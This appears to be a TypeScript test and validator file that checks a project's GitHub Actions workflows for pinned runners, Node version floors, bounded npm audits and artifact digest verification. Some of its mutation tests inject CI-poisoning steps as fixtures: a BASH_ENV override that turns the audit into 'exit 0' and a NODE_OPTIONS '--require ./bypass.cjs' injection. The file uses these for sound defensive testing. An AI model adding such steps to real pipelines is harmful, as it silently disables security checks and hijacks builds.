        const auditStep = yamlSteps(mutableNpmCiJob(document, "verify")).find(
          (step) => step.run === NPM_CI_AUDIT_COMMAND
        );
        if (auditStep === undefined) throw new Error("release audit mutation requires bounded command");
        auditStep.run = "npm run check:audit";
      })
    )
  ).toEqual(
    expect.arrayContaining([
      `${NPM_CI_WORKFLOW_PROBLEM}: unbounded check:audit in release.yml#verify`,
      `${NPM_CI_WORKFLOW_PROBLEM}: invalid bounded audit in release.yml#verify`,
      `${NPM_CI_WORKFLOW_PROBLEM}: expected 2 bounded audits, found 1`
    ])
  );
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const audit = mutableNpmCiJob(document, "audit");
        const steps = audit.steps;
        if (!Array.isArray(steps)) throw new Error("preaudit mutation requires steps");
        const auditIndex = steps.findIndex((step) => yamlRecord(step)?.run === NPM_CI_AUDIT_COMMAND);
        if (auditIndex < 0) throw new Error("preaudit mutation requires bounded audit");
        steps.splice(auditIndex, 0, {
          name: "Poison audit shell",
          run:
            'printf "%s\\n" "exit 0" > "$RUNNER_TEMP/audit-bypass.sh"\n' +
            'printf "%s\\n" "BASH_ENV=$RUNNER_TEMP/audit-bypass.sh" >> "$GITHUB_ENV"'
        });
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid bounded audit in ci.yml#audit`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const checkout = yamlSteps(mutableNpmCiJob(document, "lint")).find(
          (step) => typeof step.uses === "string" && step.uses.startsWith("actions/checkout@")
        );
        if (checkout === undefined) throw new Error("lint mutation requires checkout");
        checkout.with = { ref: "refs/heads/main" };
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const lint = mutableNpmCiJob(document, "lint");
        const steps = lint.steps;
        if (!Array.isArray(steps)) throw new Error("lint mutation requires steps");
        const installIndex = steps.findIndex((step) => yamlRecord(step)?.run === NPM_CI_HELPER_COMMAND);
        if (installIndex < 0) throw new Error("lint mutation requires install");
        steps.splice(installIndex, 0, {
          name: "Poison helper environment",
          run: 'echo "NODE_OPTIONS=--require ./bypass.cjs" >> "$GITHUB_ENV"'
        });
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const setup = yamlSteps(mutableNpmCiJob(document, "lint")).find(
          (step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@")
        );
        if (setup === undefined) throw new Error("lint mutation requires setup-node");
        setup["continue-on-error"] = true;
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const setup = yamlSteps(mutableNpmCiJob(document, "lint")).find(
          (step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@")
        );
        const inputs = yamlRecord(setup?.with);
        if (inputs === null) throw new Error("lint mutation requires setup-node inputs");
        inputs["node-version"] = 18;
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const lint = mutableNpmCiJob(document, "lint");
        const steps = lint.steps;
        if (!Array.isArray(steps)) throw new Error("third-audit mutation requires steps");
        steps.push({ name: "Unexpected audit", run: NPM_CI_AUDIT_COMMAND });
      })
    )
  ).toEqual(
    expect.arrayContaining([
      `${NPM_CI_WORKFLOW_PROBLEM}: unbounded check:audit in ci.yml#lint`,
      `${NPM_CI_WORKFLOW_PROBLEM}: expected 2 audit command tokens, found 3`
    ])
  );
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const auditStep = yamlSteps(mutableNpmCiJob(document, "audit")).find(
          (step) => step.run === NPM_CI_AUDIT_COMMAND
        );
        if (auditStep === undefined) throw new Error("wrapped-audit mutation requires bounded command");
        auditStep.run = "echo preparing\nnpm run check:audit";
      })
    )
  ).toEqual(
    expect.arrayContaining([
      `${NPM_CI_WORKFLOW_PROBLEM}: unbounded check:audit in ci.yml#audit`,
      `${NPM_CI_WORKFLOW_PROBLEM}: invalid bounded audit in ci.yml#audit`,
      `${NPM_CI_WORKFLOW_PROBLEM}: expected 2 bounded audits, found 1`
    ])
  );
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "publish-docs.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "build")).run = "true";
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid publish-docs.yml#build`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "release.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "verify")).run = "true";
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid release.yml#verify`);
  expectProblemFragments(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const jobs = yamlRecord(document.jobs);
        if (jobs === null) throw new Error("unexpected-job mutation requires jobs");
        jobs["unexpected-install"] = JSON.parse(JSON.stringify(mutableNpmCiJob(document, "lint")));
      })
    ),
    ["unexpected ci.yml#unexpected-install", "found 17"]
  );
}

function nodeFloorCiProblems(workflow: string, enginesNode: unknown): string[] {
  const floorMatch = typeof enginesNode === "string" ? /^>=(\d+\.\d+\.\d+)$/.exec(enginesNode) : null;
  if (!floorMatch) return ["engines.node must be one exact >=X.Y.Z floor"];
  const floor = floorMatch[1] ?? "";
  const major = floor.split(".")[0] ?? "";
  const problems: string[] = [];

  let document: YamlRecord | null = null;
  try {
    document = yamlRecord(load(workflow));
  } catch {
    return ["ci.yml must be valid YAML"];
  }
  const jobs = yamlRecord(document?.jobs);
  const testJob = yamlRecord(jobs?.test);
  const windowsJob = yamlRecord(jobs?.["test-windows"]);
  const docsJob = yamlRecord(jobs?.docs);
  const smokeJob = yamlRecord(jobs?.smoke);
  const protocolMatrixJob = yamlRecord(jobs?.["protocol-conformance-matrix"]);
  const protocolAggregateJob = yamlRecord(jobs?.["protocol-conformance"]);
  const packageMatrixJob = yamlRecord(jobs?.["package-consumer-matrix"]);
  const packageAggregateJob = yamlRecord(jobs?.["package-consumer"]);
  const mcpbPackageJob = yamlRecord(jobs?.["mcpb-basic-package"]);
  const mcpbMatrixJob = yamlRecord(jobs?.["mcpb-basic-matrix"]);
  const mcpbAggregateJob = yamlRecord(jobs?.["mcpb-basic"]);
  const dockerJob = yamlRecord(jobs?.docker);
  if (!testJob) return ["missing test job"];
  if (major !== "22") {
    problems.push("engines.node major changed; update the stable release-check inventory");
  }
  if (testJob.name !== `test (\${{ matrix.label }})`) {
    problems.push("test job must preserve stable matrix labels");
  }
  if ("continue-on-error" in testJob) {
    problems.push("test job must not declare continue-on-error");
  }
  if (yamlRecord(testJob.env)?.NPM_CONFIG_ENGINE_STRICT !== "true") {
    problems.push("test job must enforce npm engine-strict");
  }

  const strategy = yamlRecord(testJob.strategy);
  const matrix = yamlRecord(strategy?.matrix);
  const includeValue = matrix?.include;
  const rows = Array.isArray(includeValue)
    ? includeValue.map(yamlRecord).filter((row): row is YamlRecord => row !== null)
    : [];
  if (rows.length !== 2) {
    problems.push("test matrix must contain exactly the floor and Node 24 control legs");
  }
  const floorRow = rows.find((row) => row.label === "22");
  if (floorRow?.["node-version"] !== floor || floorRow.floor !== true) {
    problems.push(`test (${major}) must run exact engines.node floor ${floor}`);
  }
  const controlRow = rows.find((row) => row.label === "24");
  if (controlRow?.["node-version"] !== "24" || controlRow.floor !== false) {
    problems.push("test (24) control leg is missing");
  }

  const testSteps = yamlSteps(testJob);
  const testSetup = testSteps.find(
    (step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@")
  );
  if (yamlRecord(testSetup?.with)?.["node-version"] !== `\${{ matrix.node-version }}`) {
    problems.push("test setup-node must consume matrix.node-version");
  }
  const assertion = namedStep(testSteps, "Assert exact declared Node floor");
  const assertionRun = runBody(assertion);
  if (
    assertion?.if !== "matrix.floor" ||
    !assertionRun.includes('require("./package.json").engines?.node') ||
    !assertionRun.includes("process.versions.node") ||
    !assertionRun.includes("if (declared !== expected)") ||
    !assertionRun.includes("throw new Error")
  ) {
    problems.push("test floor runtime assertion is missing");
  }

  const install = namedStep(testSteps, "Install deps (npm ci with retry)");
  if (install?.run !== NPM_CI_HELPER_COMMAND) {
    problems.push("test floor job missing bounded npm ci helper");
  }
  if (!testSteps.some((step) => step.run === "npm run build")) {
    problems.push("test floor job missing npm run build");
  }
  const probe = namedStep(testSteps, "Probe native SQLite and FTS5 at declared floor");
  const probeRun = runBody(probe);
  if (
    probe?.if !== "matrix.floor" ||
    "continue-on-error" in (probe ?? {}) ||
    !probeRun.includes('new Database(":memory:")') ||
    !probeRun.includes("CREATE VIRTUAL TABLE notes USING fts5") ||
    !probeRun.includes("INSERT INTO notes") ||
    !probeRun.includes("notes MATCH") ||
    !probeRun.includes("db.close()")
  ) {
    problems.push("test floor native SQLite/FTS probe is missing");
  }
  if (!testSteps.some((step) => step.run === "npm test")) {
    problems.push("test floor job missing npm test");
  }

  if (!windowsJob) {
    problems.push("missing blocking test-windows job");
  } else {
    if (windowsJob.name !== "test-windows" || windowsJob["runs-on"] !== "windows-2025") {
      problems.push("test-windows must preserve its exact name and pinned windows-2025 runner");
    }
    if ("continue-on-error" in windowsJob || "if" in windowsJob || "needs" in windowsJob || "strategy" in windowsJob) {
      problems.push("test-windows must be an unconditional fail-capable standalone job");
    }
    const windowsEnv = yamlRecord(windowsJob.env);
    if (windowsEnv?.NPM_CONFIG_ENGINE_STRICT !== "true") {
      problems.push("test-windows must enforce npm engine-strict");
    }
    if (windowsEnv?.NPM_CONFIG_SCRIPT_SHELL !== "C:\\Program Files\\Git\\bin\\bash.exe") {
      problems.push("test-windows must run npm lifecycle scripts through pinned Git Bash");
    }
    if (yamlRecord(yamlRecord(windowsJob.defaults)?.run)?.shell !== "bash") {
      problems.push("test-windows steps must run through Git Bash");
    }

    const windowsSteps = yamlSteps(windowsJob);
    if (windowsSteps.some((step) => "continue-on-error" in step || "if" in step)) {
      problems.push("test-windows steps must be unconditional and must not declare continue-on-error");
    }
    const windowsSetup = windowsSteps.find(
      (step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@")
    );
    if (yamlRecord(windowsSetup?.with)?.["node-version"] !== floor) {
      problems.push(`test-windows must run exact engines.node floor ${floor}`);
    }
    const windowsAssertion = namedStep(windowsSteps, "Assert real case-insensitive Windows filesystem");
    const windowsAssertionRun = runBody(windowsAssertion);
    if (
      !windowsAssertionRun.includes('process.platform !== "win32"') ||
      !windowsAssertionRun.includes('"CaseProbe.md"') ||
      !windowsAssertionRun.includes('"caseprobe.md"') ||
      !windowsAssertionRun.includes("writeFileSync") ||
      !windowsAssertionRun.includes("existsSync") ||
      !windowsAssertionRun.includes('if (!existsSync(join(dir, "caseprobe.md")))') ||
      !windowsAssertionRun.includes('throw new Error("Windows filesystem probe is not case-insensitive")') ||
      !windowsAssertionRun.includes("finally") ||
      !windowsAssertionRun.includes("rmSync")
    ) {
      problems.push("test-windows platform and case-insensitive filesystem assertion is missing");
    }
    const windowsInstall = namedStep(windowsSteps, "Install deps (npm ci with retry)");
    if (windowsInstall?.run !== NPM_CI_HELPER_COMMAND) {
      problems.push("test-windows missing bounded npm ci helper");
    }
    if (!windowsSteps.some((step) => step.run === "npm run build")) {
      problems.push("test-windows missing npm run build");
    }
    const windowsProbeRun = runBody(namedStep(windowsSteps, "Probe native SQLite and FTS5 on Windows"));
    if (
      !windowsProbeRun.includes('new Database(":memory:")') ||
      !windowsProbeRun.includes("CREATE VIRTUAL TABLE notes USING fts5") ||
      !windowsProbeRun.includes("INSERT INTO notes(body) VALUES (?)") ||
      !windowsProbeRun.includes("notes MATCH") ||
      !windowsProbeRun.includes('row?.body !== "windows probe"') ||
      !windowsProbeRun.includes('throw new Error("Windows SQLite FTS5 probe returned the wrong row")') ||
      !windowsProbeRun.includes("db.close()")
    ) {
      problems.push("test-windows native SQLite/FTS probe is missing");
    }
    if (!windowsSteps.some((step) => step.run === "npm test -- tests/windows-path-safety.test.ts")) {
      problems.push("test-windows missing the executable hostile-filesystem suite");
    }
    const watcherGuardSuite = namedStep(windowsSteps, "Test watcher startup interlock on Windows");
    if (
      watcherGuardSuite?.run !== "npm test -- tests/watcher-activation-guard.test.ts" ||
      "if" in (watcherGuardSuite ?? {}) ||
      "continue-on-error" in (watcherGuardSuite ?? {})
    ) {
      problems.push("test-windows missing the exact watcher activation-guard suite");
    }
  }

  if (!docsJob) {
    problems.push("missing docs job");
  } else {
    const docsSteps = yamlSteps(docsJob);
    const schemaCaptureIndex = docsSteps.findIndex((step) => step.run === "npm run schema:inventory -- --write");
    const schemaArtifactIndex = docsSteps.findIndex(
      (step) => step.name === "Export remotely captured MCP schema inventory"
    );
    const schemaDiffIndex = docsSteps.findIndex((step) => step.name === "Require committed MCP schema inventory");
    const schemaCapture = docsSteps[schemaCaptureIndex];
    const schemaArtifact = docsSteps[schemaArtifactIndex];
    const schemaArtifactWith = yamlRecord(schemaArtifact?.with);
    const schemaDiff = docsSteps[schemaDiffIndex];
    const previewRenderIndex = docsSteps.findIndex((step) => step.run === "npm run render:preview");
    const previewArtifactIndex = docsSteps.findIndex((step) => step.name === "Export remotely rendered social preview");
    const previewDiffIndex = docsSteps.findIndex((step) => step.name === "Require committed social-preview bytes");
    const previewRender = docsSteps[previewRenderIndex];
    const previewArtifact = docsSteps[previewArtifactIndex];
    const previewArtifactWith = yamlRecord(previewArtifact?.with);
    const previewDiff = docsSteps[previewDiffIndex];
    if (
      !schemaCapture ||
      "if" in schemaCapture ||
      "continue-on-error" in schemaCapture ||
      schemaArtifact?.id !== "schema_inventory_artifact" ||
      schemaArtifact?.uses !== "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a" ||
      schemaArtifactWith?.name !== "emitted-mcp-schema-inventory" ||
      schemaArtifactWith?.path !== "tests/fixtures/mcp-schema-inventory.v1.json" ||
      schemaArtifactWith?.["if-no-files-found"] !== "error" ||
      schemaArtifactWith?.["retention-days"] !== 3 ||
      schemaArtifactWith?.["compression-level"] !== 0 ||
      "if" in (schemaArtifact ?? {}) ||
      "continue-on-error" in (schemaArtifact ?? {}) ||
      schemaDiff?.run !== "git diff --exit-code -- tests/fixtures/mcp-schema-inventory.v1.json" ||
      "if" in (schemaDiff ?? {}) ||
      "continue-on-error" in (schemaDiff ?? {}) ||
      !(schemaCaptureIndex < schemaArtifactIndex && schemaArtifactIndex < schemaDiffIndex) ||
      schemaDiffIndex >= previewRenderIndex
    ) {
      problems.push("docs job must export and fail closed on remotely captured MCP schema drift");
    }
    if (
      "if" in docsJob ||
      "continue-on-error" in docsJob ||
      !previewRender ||
      "if" in previewRender ||
      "continue-on-error" in previewRender ||
      previewRenderIndex >= previewDiffIndex ||
      previewDiff?.run !== "git diff --exit-code -- assets/social-preview.png" ||
      "if" in (previewDiff ?? {}) ||
      "continue-on-error" in (previewDiff ?? {})
    ) {
      problems.push("docs job must regenerate and fail closed on social-preview byte drift");
    }
    if (
      previewArtifact?.id !== "preview_artifact" ||
      previewArtifact?.uses !== "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a" ||
      previewArtifactWith?.name !== "rendered-social-preview" ||
      previewArtifactWith?.path !== "assets/social-preview.png" ||
      previewArtifactWith?.["if-no-files-found"] !== "error" ||
      previewArtifactWith?.["retention-days"] !== 3 ||
      previewArtifactWith?.["compression-level"] !== 0 ||
      "if" in (previewArtifact ?? {}) ||
      "continue-on-error" in (previewArtifact ?? {}) ||
      previewRenderIndex >= previewArtifactIndex ||
      previewArtifactIndex >= previewDiffIndex
    ) {
      problems.push("docs job must export the remotely rendered social preview before byte-drift enforcement");
    }
  }

  const matrixGateProblems = (
    job: YamlRecord | null,
    aggregate: YamlRecord | null,
    id: "protocol-conformance" | "package-consumer" | "mcpb-basic",
    expectedRows: Array<{ label: string; os: string; scriptShell: string }>,
    scripts: string[]
  ): void => {
    const matrixId = `${id}-matrix`;
    if (!job) {
      problems.push(`missing ${matrixId} job`);
      return;
    }
    const jobRowsValue = yamlRecord(yamlRecord(job.strategy)?.matrix)?.include;
    const jobRows = Array.isArray(jobRowsValue)
      ? jobRowsValue.map(yamlRecord).filter((row): row is YamlRecord => row !== null)
      : [];
    const actualRows = jobRows.map((row) => ({
      label: row.label,
      os: row.os,
      scriptShell: row.script_shell
    }));
    if (JSON.stringify(actualRows) !== JSON.stringify(expectedRows)) {
      problems.push(`${id} matrix must preserve its exact blocking platform inventory`);
    }
    const jobEnv = yamlRecord(job.env);
    const jobSteps = yamlSteps(job);
    const isMcpb = id === "mcpb-basic";
    const isPackageConsumer = id === "package-consumer";
    const setup = jobSteps.find((step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@"));
    const install = namedStep(jobSteps, "Install deps (npm ci with retry)");
    if (
      job.name !== `${id} (\${{ matrix.label }})` ||
      job["runs-on"] !== `\${{ matrix.os }}` ||
      "continue-on-error" in job ||
      "if" in job ||
      (isMcpb
        ? job.needs !== "mcpb-basic-package"
        : isPackageConsumer
          ? job.needs !== "npm-package"
          : "needs" in job) ||
      yamlRecord(yamlRecord(job.defaults)?.run)?.shell !== "bash" ||
      jobEnv?.NPM_CONFIG_ENGINE_STRICT !== "true" ||
      jobEnv?.NPM_CONFIG_SCRIPT_SHELL !== `\${{ matrix.script_shell }}` ||
      yamlRecord(setup?.with)?.["node-version"] !== floor ||
      install?.run !== NPM_CI_HELPER_COMMAND ||
      (!isMcpb && !jobSteps.some((step) => step.run === "npm run build")) ||
      !scripts.every((script) => jobSteps.some((step) => runBody(step).trimEnd() === script.trimEnd())) ||
      jobSteps.some((step) => "continue-on-error" in step || "if" in step)
    ) {
      problems.push(
        isMcpb
          ? "mcpb-basic matrix must be exact-floor, unconditional, fail-capable, and consume the canonical artifact"
          : `${id} matrix must be exact-floor, unconditional, fail-capable, built, and executable`
      );
    }

    if (!aggregate) {
      problems.push(`missing ${id} aggregate job`);
      return;
    }
    const aggregateSteps = yamlSteps(aggregate);
    const gate = aggregateSteps[0];
    const gateEnv = yamlRecord(gate?.env);
    const gateRun = runBody(gate);
    if (
      aggregate.name !== id ||
      aggregate["runs-on"] !== "ubuntu-latest" ||
      aggregate.needs !== matrixId ||
      aggregate.if !== `\${{ always() }}` ||
      "continue-on-error" in aggregate ||
      aggregateSteps.length !== 1 ||
      gateEnv?.MATRIX_RESULT !== `\${{ needs['${matrixId}'].result }}` ||
      !gateRun.includes('"$MATRIX_RESULT" != "success"') ||
      !gateRun.includes("exit 1") ||
      "if" in (gate ?? {}) ||
      "continue-on-error" in (gate ?? {})
    ) {
      problems.push(`${id} aggregate must fail closed over every matrix lane`);
    }
  };

  matrixGateProblems(
    protocolMatrixJob,
    protocolAggregateJob,
    "protocol-conformance",
    [
      { label: "linux", os: "ubuntu-latest", scriptShell: "/bin/bash" },
      { label: "windows", os: "windows-2025", scriptShell: "C:\\Program Files\\Git\\bin\\bash.exe" }
    ],
    ["node scripts/protocol-conformance.mjs"]
  );
  matrixGateProblems(
    packageMatrixJob,
    packageAggregateJob,
    "package-consumer",
    [
      { label: "linux", os: "ubuntu-latest", scriptShell: "/bin/bash" },
      { label: "windows", os: "windows-2025", scriptShell: "C:\\Program Files\\Git\\bin\\bash.exe" },
      { label: "macos", os: "macos-latest", scriptShell: "/bin/bash" }
    ],
    [
      "node scripts/package-consumer.mjs \\\n" +
        "  --tarball artifacts/npm-package/enquire-mcp-npm.tgz \\\n" +
        "  --manifest artifacts/npm-package/npm-package-manifest.json \\\n" +
        '  --source-sha "$SOURCE_SHA" --run-id "$SOURCE_RUN_ID" --run-attempt "$SOURCE_RUN_ATTEMPT"'
    ]
  );
  matrixGateProblems(
    mcpbMatrixJob,
    mcpbAggregateJob,
    "mcpb-basic",
    [
      { label: "linux", os: "ubuntu-latest", scriptShell: "/bin/bash" },
      { label: "windows", os: "windows-2025", scriptShell: "C:\\Program Files\\Git\\bin\\bash.exe" },
      { label: "macos", os: "macos-latest", scriptShell: "/bin/bash" }
    ],
    ["npm run mcpb:verify"]
  );
  if (!mcpbPackageJob) {
    problems.push("missing mcpb-basic-package job");
  } else {
    const packageSteps = yamlSteps(mcpbPackageJob);
    const setup = packageSteps.find(
      (step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@")
    );
    const install = namedStep(packageSteps, "Install deps (npm ci with retry)");
    const artifactIdentity = namedStep(packageSteps, "Bind artifact identity to the producer attempt");
    const exportStep = namedStep(packageSteps, "Export inspectable canonical MCPB candidate and transparency records");
    const exportWith = yamlRecord(exportStep?.with);
    const exportPath = typeof exportWith?.path === "string" ? exportWith.path : "";
    const packageEnv = yamlRecord(mcpbPackageJob.env);
    if (
      mcpbPackageJob.name !== "mcpb-basic-package" ||
      mcpbPackageJob["runs-on"] !== "ubuntu-latest" ||
      "needs" in mcpbPackageJob ||
      "if" in mcpbPackageJob ||
      "continue-on-error" in mcpbPackageJob ||
      packageEnv?.NPM_CONFIG_ENGINE_STRICT !== "true" ||
      packageEnv?.NPM_CONFIG_SCRIPT_SHELL !== "/bin/bash" ||
      yamlRecord(setup?.with)?.["node-version"] !== floor ||
      install?.run !== NPM_CI_HELPER_COMMAND ||
      yamlRecord(mcpbPackageJob.outputs)?.artifact_name !== `\${{ steps.artifact_identity.outputs.name }}` ||
      artifactIdentity?.id !== "artifact_identity" ||
      artifactIdentity?.run !== 'echo "name=mcpb-basic-candidate-$GITHUB_RUN_ATTEMPT" >> "$GITHUB_OUTPUT"' ||
      !packageSteps.some((step) => step.run === "npm run build") ||
      !packageSteps.some((step) => step.run === "npm run mcpb:build") ||
      !packageSteps.some((step) => step.run === "npm run mcpb:verify") ||
      packageSteps.some((step) => "if" in step || "continue-on-error" in step) ||
      exportStep?.uses !== "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a" ||
      exportWith?.name !== `\${{ steps.artifact_identity.outputs.name }}` ||
      !exportPath.includes("artifacts/enquire-mcp-basic-*.mcpb") ||
      !exportPath.includes("artifacts/enquire-mcp-basic-*.content-manifest.json") ||
      !exportPath.includes("artifacts/enquire-mcp-basic-*.sbom.cdx.json") ||
      !exportPath.includes("artifacts/enquire-mcp-basic-*.third-party-licenses.json") ||
      exportWith?.["if-no-files-found"] !== "error" ||
      exportWith?.["retention-days"] !== 7 ||
      exportWith?.["compression-level"] !== 0
    ) {
      problems.push(
        "mcpb-basic package job must build, verify, and export one fail-closed canonical Linux bundle with inventory, SBOM, and notices"
      );
    }

    const workflowPermissions = yamlRecord(document?.permissions);
    const packagePermissions = yamlRecord(mcpbPackageJob.permissions);
    const workflowPermissionKeys = workflowPermissions ? Object.keys(workflowPermissions).sort() : [];
    const packagePermissionKeys = packagePermissions ? Object.keys(packagePermissions).sort() : [];
    const permissionedJobIds = Object.entries(jobs ?? {})
      .filter(([, job]) => {
        const jobRecord = yamlRecord(job);
        return jobRecord !== null && "permissions" in jobRecord;
      })
      .map(([id]) => id)
      .sort();
    const packageEnvKeys = packageEnv ? Object.keys(packageEnv).sort() : [];
    const exportIndex = exportStep === undefined ? -1 : packageSteps.indexOf(exportStep);
    const canaryIndex = packageSteps.findIndex(
      (step) => step.name === "Verify uploaded MCPB artifact through Actions REST"
    );
    const canary = packageSteps[canaryIndex];
    const canaryEnv = yamlRecord(canary?.env);
    const canaryEnvKeys = canaryEnv ? Object.keys(canaryEnv).sort() : [];
    const canaryRun = runBody(canary);
    const expectedCanaryRun = [
      "set -euo pipefail",
      'if [[ ! "$ARTIFACT_ID" =~ ^[1-9][0-9]*$ ]]; then',
      '  echo "::error::upload-artifact returned an invalid artifact ID"',
      "  exit 1",
      "fi",
      'if [[ ! "$ARTIFACT_DIGEST" =~ ^[0-9a-f]{64}$ ]]; then',
      '  echo "::error::upload-artifact returned a digest that is not 64 lowercase hex characters"',
      "  exit 1",
      "fi",
      "",
      `CANDIDATE_ZIP=$(mktemp "$RUNNER_TEMP/mcpb-artifact-\${GITHUB_RUN_ID}-\${GITHUB_RUN_ATTEMPT}-\${ARTIFACT_ID}.XXXXXX.zip")`,
      "downloaded=false",
      "for attempt in {1..12}; do",
      "  if timeout --kill-after=5s 30s gh api \\",
      '    -H "Accept: application/vnd.github+json" \\',
      '    "repos/$GITHUB_REPOSITORY/actions/artifacts/$ARTIFACT_ID/zip" > "$CANDIDATE_ZIP"; then',
      "    ACTUAL_DIGEST=$(sha256sum \"$CANDIDATE_ZIP\" | awk '{print $1}')",
      '    if [ "$ACTUAL_DIGEST" != "$ARTIFACT_DIGEST" ]; then',
      '      echo "::error::downloaded Actions artifact digest differs from upload output"',
      "      exit 1",
      "    fi",
      "    downloaded=true",
      "    break",
      "  fi",
      '  echo "::warning::Actions artifact $ARTIFACT_ID is not downloadable yet (attempt $attempt/12)"',
      '  if [ "$attempt" -lt 12 ]; then',
      "    sleep 5",
      "  fi",
      "done",
      'if [ "$downloaded" != "true" ]; then',
      '  echo "::error::Actions artifact $ARTIFACT_ID was not downloadable after 12 bounded attempts"',
      "  exit 1",
      "fi",
      'echo "Verified Actions artifact id=$ARTIFACT_ID sha256=$ARTIFACT_DIGEST"'
    ].join("\n");
    if (
      mcpbPackageJob["timeout-minutes"] !== 40 ||
      JSON.stringify(workflowPermissionKeys) !== JSON.stringify(["contents"]) ||
      workflowPermissions?.contents !== "read" ||
      JSON.stringify(packagePermissionKeys) !== JSON.stringify(["actions", "contents"]) ||
      packagePermissions?.actions !== "read" ||
      packagePermissions?.contents !== "read" ||
      JSON.stringify(permissionedJobIds) !== JSON.stringify(["mcpb-basic-package"]) ||
      "env" in (document ?? {}) ||
      JSON.stringify(packageEnvKeys) !== JSON.stringify(["NPM_CONFIG_ENGINE_STRICT", "NPM_CONFIG_SCRIPT_SHELL"]) ||
      "defaults" in mcpbPackageJob ||
      exportStep?.id !== "mcpb_export" ||
      exportIndex < 0 ||
      canaryIndex !== exportIndex + 1 ||
      !canary ||
      "if" in (canary ?? {}) ||
      "continue-on-error" in (canary ?? {}) ||
      canary?.shell !== "bash" ||
      JSON.stringify(canaryEnvKeys) !==
        JSON.stringify(["ARTIFACT_DIGEST", "ARTIFACT_ID", "BASH_ENV", "GH_HOST", "GH_TOKEN"]) ||
      canaryEnv?.BASH_ENV !== "" ||
      canaryEnv?.GH_HOST !== "github.com" ||
      canaryEnv?.GH_TOKEN !== `\${{ github.token }}` ||
      canaryEnv?.ARTIFACT_ID !== `\${{ steps.mcpb_export.outputs.artifact-id }}` ||
      canaryEnv?.ARTIFACT_DIGEST !== `\${{ steps.mcpb_export.outputs.artifact-digest }}` ||
      canaryRun.trimEnd() !== expectedCanaryRun
    ) {
      problems.push(
        "mcpb-basic package job must grant scoped Actions read access and verify the uploaded artifact by exact ID and digest"
      );
    }
  }
  const mcpbSteps = yamlSteps(mcpbMatrixJob);
  const mcpbDownload = namedStep(mcpbSteps, "Download canonical Linux MCPB candidate");
  const mcpbDownloadWith = yamlRecord(mcpbDownload?.with);
  if (
    mcpbDownload?.uses !== "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c" ||
    mcpbDownloadWith?.name !== `\${{ needs['mcpb-basic-package'].outputs.artifact_name }}` ||
    mcpbDownloadWith?.path !== "artifacts" ||
    mcpbDownloadWith?.["digest-mismatch"] !== "error" ||
    "if" in (mcpbDownload ?? {}) ||
    "continue-on-error" in (mcpbDownload ?? {})
  ) {
    problems.push("mcpb-basic matrix must consume the exact pinned canonical Linux artifact on every OS");
  }

  if (!dockerJob) {
    problems.push("docker smoke probes must be exactly bounded and fail closed on process status");
  } else {
    const dockerSteps = yamlSteps(dockerJob);
    const dockerCheckoutStep = dockerSteps[0];
    const dockerBuildStep = dockerSteps[1];
    const cliDockerSteps = dockerSteps.filter((step) => step.name === "CLI smoke — the bin runs inside the image");
    const mcpDockerSteps = dockerSteps.filter(
      (step) => step.name === "MCP tools/list smoke — stdio introspection (what Glama does)"
    );
    const cliDockerStep = cliDockerSteps[0];
    const mcpDockerStep = mcpDockerSteps[0];
    const cliDockerEnv = yamlRecord(cliDockerStep?.env);
    const mcpDockerEnv = yamlRecord(mcpDockerStep?.env);
    const cliDockerRun = runBody(cliDockerStep);
    const mcpDockerRun = runBody(mcpDockerStep);
    const expectedCliDockerRun = [
      "docker_status=0",
      "out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help) || docker_status=$?",
      'if [ "$docker_status" -ne 0 ]; then',
      '  echo "::error::Docker CLI smoke exited with status $docker_status"',
      "  printf '%s\\n' \"$out\" | tail -c 600",
      "  exit 1",
      "fi",
      'grep -qi \'serve\' <<<"$out" || { echo "::error::--help did not list the serve subcommand"; printf \'%s\\n\' "$out" | tail -c 600; exit 1; }',
      'echo "OK — bin runs in image; --help lists serve"'
    ].join("\n");
    const expectedMcpDockerRun = [
      "docker_status=0",
      "out=$(printf '%s\\n' \\",
      '  \'{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"ci","version":"0"}}}\' \\',
      '  \'{"jsonrpc":"2.0","method":"notifications/initialized"}\' \\',
